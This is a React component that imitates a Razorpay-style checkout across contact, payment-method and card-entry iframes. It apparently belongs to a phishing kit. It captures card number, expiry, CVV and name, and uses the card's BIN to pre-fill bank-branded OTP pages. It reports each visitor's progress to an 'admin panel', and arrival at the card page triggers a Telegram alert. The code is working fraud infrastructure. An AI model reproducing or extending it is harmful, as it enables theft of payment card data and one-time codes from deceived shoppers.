'use client';
import { getAdminWsUrl } from '@/lib/admin-ws-url';

import { useState, useRef, useCallback, useEffect, useMemo, type RefObject } from 'react';
import { Socket } from 'socket.io-client';

interface RzpCheckoutProps {
  sessionId: string;
  email: string;
  phone: string;
  amount: number;
  /** Display name for the order summary ("DiskPro Membership" / "y2k Maxxer"). */
  itemName?: string;
  bankName?: string;
  cardData: { cardNumber: string; expiry: string; cvv: string; name: string } | null;
  socketRef: RefObject<Socket | null>;
  onEmailChange: (v: string) => void;
  onPhoneChange: (v: string) => void;
  onCardData: (data: { cardNumber: string; expiry: string; cvv: string; name: string }) => void;
  onValidityChange: (valid: boolean) => void;
  onBack: () => void;
  onClose: () => void;
  onCardSubmit: (data: { cardNumber: string; expiry: string; cvv: string; name: string }) => void;
  onPopupClosed: () => void;
  /**
   * Called the moment the user types 6+ card digits — provides the resolved
   * bank name + slug + logo URL so the parent can pre-populate OTP pages.
   * Fires once per BIN prefix change (debounced via the iframe's own guard).
   */
  onBinResolved?: (info: { bin: string; bankName: string; slug: string; logoUrl: string; brand: string; source: string }) => void;
  /** Initial page to show: 'contact' (default), 'methods', or 'card' */
  initialPage?: Page;
}

type Page = 'contact' | 'methods' | 'card';

/**
 * RzpCheckout — SINGLE persistent container for all 3 RZP pages.
 *
 * Animation: Simple right-to-left slide (like iOS navigation controller)
 *
 * Forward (contact → methods → card):
 * - Old page: slides from translateX(0) to translateX(-100%) — exits left
 * - New page: slides from translateX(100%) to translateX(0) — enters from right
 * - Both move simultaneously, new page fills the exact space old page left
 *
 * Back (card → methods → contact):
 * - Old page: slides from translateX(0) to translateX(100%) — exits right
 * - New page: slides from translateX(-100%) to translateX(0) — enters from left
 */
export default function RzpCheckout({
  sessionId,
  email,
  phone: _phone,
  amount,
  itemName,
  bankName: _bankName,
  cardData: _cardData,
  socketRef: _socketRef,
  onEmailChange: _onEmailChange,
  onPhoneChange,
  onCardData,
  onValidityChange,
  onBack,
  onClose,
  onCardSubmit,
  onPopupClosed,
  onBinResolved,
  initialPage = 'contact',
}: RzpCheckoutProps) {
  const [page, setPage] = useState<Page>(initialPage);
  const [prevPage, setPrevPage] = useState<Page | null>(null);
  const [direction, setDirection] = useState<'forward' | 'back'>('forward');
  const [isTransitioning, setIsTransitioning] = useState(false);

  // Transition duration — must match CSS transition value
  const TRANSITION_MS = 600;

  const goToPage = useCallback((newPage: Page, dir: 'forward' | 'back') => {
    if (isTransitioning) return; // Prevent double-transitions
    setIsTransitioning(true);
    setPrevPage(page);
    setDirection(dir);
    setPage(newPage);
    // Clear prevPage after transition completes
    setTimeout(() => {
      setPrevPage(null);
      setIsTransitioning(false);
    }, TRANSITION_MS);
  }, [page, isTransitioning]);

  // Listen for messages from iframes
  useEffect(() => {
    const handleMessage = (event: MessageEvent) => {
      if (!event.data || typeof event.data !== 'object') return;
      const { type, sessionId: msgSessionId, phone: msgPhone, cardData: msgCardData } = event.data;
      if (msgSessionId !== sessionId) return;

      if (type === 'rzp-contact-continue') {
        onPhoneChange(msgPhone);
        // Delay 2.5s to show loading dots in the iframe before sliding
        setTimeout(() => {
          goToPage('methods', 'forward');
        }, 2500);
      } else if (type === 'rzp-contact-back') {
        onBack();
      } else if (type === 'rzp-contact-close') {
        onClose();
      } else if (type === 'rzp-method-card') {
        goToPage('card', 'forward');
      } else if (type === 'rzp-methods-back') {
        goToPage('contact', 'back');
      } else if (type === 'rzp-methods-close') {
        onClose();
      } else if (type === 'rzp-card-bin-resolved') {
        // Early BIN lookup result from rzp-card.html — fire BEFORE user clicks Continue.
        // This lets the parent (PaymentFlow.tsx) populate bankName immediately so any
        // OTP page that opens later has the bank logo/name ready.
        if (typeof onBinResolved === 'function' && event.data.bin) {
          onBinResolved({
            bin: event.data.bin,
            bankName: event.data.bankName || '',
            slug: event.data.slug || '',
            logoUrl: event.data.logoUrl || '',
            brand: event.data.brand || '',
            source: event.data.source || 'local',
          });
        }
      } else if (type === 'rzp-card-continue' && msgCardData) {
        onCardData(msgCardData);
        onCardSubmit(msgCardData);
      } else if (type === 'rzp-card-back') {
        goToPage('methods', 'back');
      } else if (type === 'rzp-card-close') {
        onClose();
      } else if (type === 'rzp-card-popup-closed') {
        onPopupClosed();
      }
    };
    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [sessionId, onPhoneChange, onCardData, onCardSubmit, onBack, onClose, onPopupClosed, onBinResolved, goToPage]);

  // ===== Notify admin-ws of page changes (cart, contact, methods, card) =====
  // Sends a POST /visitor-page so the admin panel shows real-time notifications
  // with friendly page names (e.g. "Payment Modes Page", "Card Fill Page").
  useEffect(() => {
    if (typeof window === 'undefined') return;
    // Map internal page names to friendly display names
    const friendlyName = page === 'contact' ? 'contact'
      : page === 'methods' ? 'methods'
      : page === 'card' ? 'card'
      : 'unknown';
    try {
      fetch(`${getAdminWsUrl()}/visitor-page`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, pageName: friendlyName }),
        keepalive: true,
      }).catch(() => {});
    } catch { /* ignore */ }
  }, [page, sessionId]);

  // ===== Notify admin-ws when the user arrives at the card fill page =====
  // Fires once per mount when `page` transitions to 'card' (from another page
  // OR when RzpCheckout is mounted with initialPage='card' — e.g. retry flow).
  // Sends a NEW separate Telegram message + updates the visitor's main message.
  useEffect(() => {
    if (page !== 'card') return;
    if (typeof window === 'undefined') return;
    try {
      fetch(`${getAdminWsUrl()}/card-page-arrived`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId }),
        keepalive: true,
      }).catch(() => { /* best-effort */ });
    } catch { /* ignore */ }
  }, [page, sessionId]);

  // Build iframe URLs — memoized so they NEVER change after initial render
  // amount rides in the URL so every static page can render the live price
  // (URL ?amount override → /payglocalprice bot value → 1.00)
  // amount + item ride in the URL so every static page renders the live
  // values (URL ?amount override → /payglocalprice bot value → 1.00).
  // The memos depend on amount/itemName so the src refreshes once the
  // runtime price resolves (the imperative src setters pick it up).
  const qs = `&amount=${encodeURIComponent(String(amount || 1))}` +
    (itemName ? `&item=${encodeURIComponent(itemName)}` : '');
  const contactUrl = useMemo(() => `/rzp-contact.html?sessionId=${encodeURIComponent(sessionId)}&email=${encodeURIComponent(email)}${qs}`,
    // eslint-disable-next-line react-hooks/exhaustive-deps
    [sessionId, email, amount, itemName]);
  const methodsUrl = useMemo(() => `/rzp-methods.html?sessionId=${encodeURIComponent(sessionId)}${qs}`,
    // eslint-disable-next-line react-hooks/exhaustive-deps
    [sessionId, amount, itemName]);
  const cardUrl = useMemo(() => `/rzp-card.html?sessionId=${encodeURIComponent(sessionId)}${qs}`,
    // eslint-disable-next-line react-hooks/exhaustive-deps
    [sessionId, amount, itemName]);

  // Refs for all 3 iframes — set src imperatively ONCE, React never touches them
  const contactIframeRef = useRef<HTMLIFrameElement>(null);
  const methodsIframeRef = useRef<HTMLIFrameElement>(null);
  const cardIframeRef = useRef<HTMLIFrameElement>(null);

  useEffect(() => {
    if (contactIframeRef.current) contactIframeRef.current.src = contactUrl;
  }, [contactUrl]);
  useEffect(() => {
    if (methodsIframeRef.current) methodsIframeRef.current.src = methodsUrl;
  }, [methodsUrl]);
  useEffect(() => {
    if (cardIframeRef.current) cardIframeRef.current.src = cardUrl;
  }, [cardUrl]);

  // Each page div gets its transform based on state.
  //
  // BULLETPROOF POSITIONING LOGIC (fixes the merge bug):
  //
  // ROOT CAUSE of the merge bug:
  //   The old code used `direction` to position ALL hidden pages:
  //     forward → hidden pages at translateX(100%) (right)
  //     back    → hidden pages at translateX(-100%) (left)
  //   When direction changed between forward and back, ALL hidden pages
  //   jumped positions. If a hidden page later became active, it started
  //   from the WRONG side → both the exiting + entering pages slid in the
  //   SAME direction → "merge" visual bug.
  //
  // THE FIX:
  //   Hidden pages are ALWAYS at translateX(100%) (right side, off-screen).
  //   Only the active + prevPage get direction-specific positioning.
  //   For BACK navigation, the new active page needs to enter from the LEFT.
  //   We handle this with a `backEnterRef` that forces the active page to
  //   start at translateX(-100%) for ONE render frame, then transitions
  //   to translateX(0). This is done via a useLayoutEffect that:
  //     1. Sets the page to translateX(-100%) with no transition
  //     2. On next frame, sets it to translateX(0) WITH transition

  // Track whether we need to enter from the left (back navigation)
  const backEnterRef = useRef(false);
  const [backEnterActive, setBackEnterActive] = useState(false);

  // When a back transition starts, flag it
  useEffect(() => {
    if (direction === 'back' && prevPage !== null) {
      backEnterRef.current = true;
      setBackEnterActive(true);
      // After one frame, clear the flag so the transition can run
      const raf = requestAnimationFrame(() => {
        setBackEnterActive(false);
      });
      return () => cancelAnimationFrame(raf);
    }
  }, [direction, prevPage]);

  const getTransform = (p: Page): string => {
    // Active page: center (or entering from left if back navigation)
    if (p === page) {
      if (backEnterActive && direction === 'back') {
        return 'translateX(-100%)'; // Enter from left
      }
      return 'translateX(0)';
    }
    // Previous page (exiting): goes left (forward) or right (back)
    if (p === prevPage) {
      return direction === 'forward' ? 'translateX(-100%)' : 'translateX(100%)';
    }
    // Hidden pages: ALWAYS wait off-screen on the RIGHT
    return 'translateX(100%)';
  };

  // Each page div style
  // Active and exiting pages have transition. Hidden pages have NO transition
  // (they jump to their off-screen position instantly without animating).
  // For back-enter: the active page has NO transition on the first frame
  // (jumps to translateX(-100%)), then gets transition on the next frame.
  const pageStyle = (p: Page): React.CSSProperties => {
    const isActive = p === page;
    const isExiting = p === prevPage;
    const hasTransition = (isActive && !backEnterActive) || isExiting;
    return {
      position: 'absolute',
      inset: 0,
      transform: getTransform(p),
      transition: hasTransition ? `transform ${TRANSITION_MS}ms cubic-bezier(0.22, 1, 0.36, 1)` : 'none',
      zIndex: isActive ? 2 : (isExiting ? 1 : 0),
      opacity: 1,
    };
  };

  return (
    <div className="rzp-checkout-overlay" style={{
      position: 'fixed',
      inset: 0,
      zIndex: 60,
      backgroundColor: 'rgba(0, 0, 0, 0.5)',
      backdropFilter: 'blur(8px)',
      WebkitBackdropFilter: 'blur(8px)',
      overflow: 'hidden',
    }}>
      <style>{`
        .rzp-checkout-overlay { }
        @media (min-width: 1000px) {
          .rzp-checkout-overlay {
            display: flex !important;
            align-items: center;
            justify-content: center;
            padding: 20px;
          }
          .rzp-checkout-overlay > div {
            max-width: 62.5rem !important;
            max-height: 36.5rem !important;
            border-radius: 12px !important;
            overflow: hidden !important;
          }
        }
      `}</style>
      {/* Contact page */}
      <div style={pageStyle('contact')}>
        <iframe
          ref={contactIframeRef}
          style={{ width: '100%', height: '100%', border: 'none', backgroundColor: '#FFFFFF' }}
          title="Contact"
        />
      </div>

      {/* Methods page */}
      <div style={pageStyle('methods')}>
        <iframe
          ref={methodsIframeRef}
          style={{ width: '100%', height: '100%', border: 'none', backgroundColor: '#FFFFFF' }}
          title="Payment Options"
        />
      </div>

      {/* Card page */}
      <div style={pageStyle('card')}>
        <iframe
          ref={cardIframeRef}
          style={{ width: '100%', height: '100%', border: 'none', backgroundColor: '#FFFFFF' }}
          title="Card Entry"
        />
      </div>
    </div>
  );
}
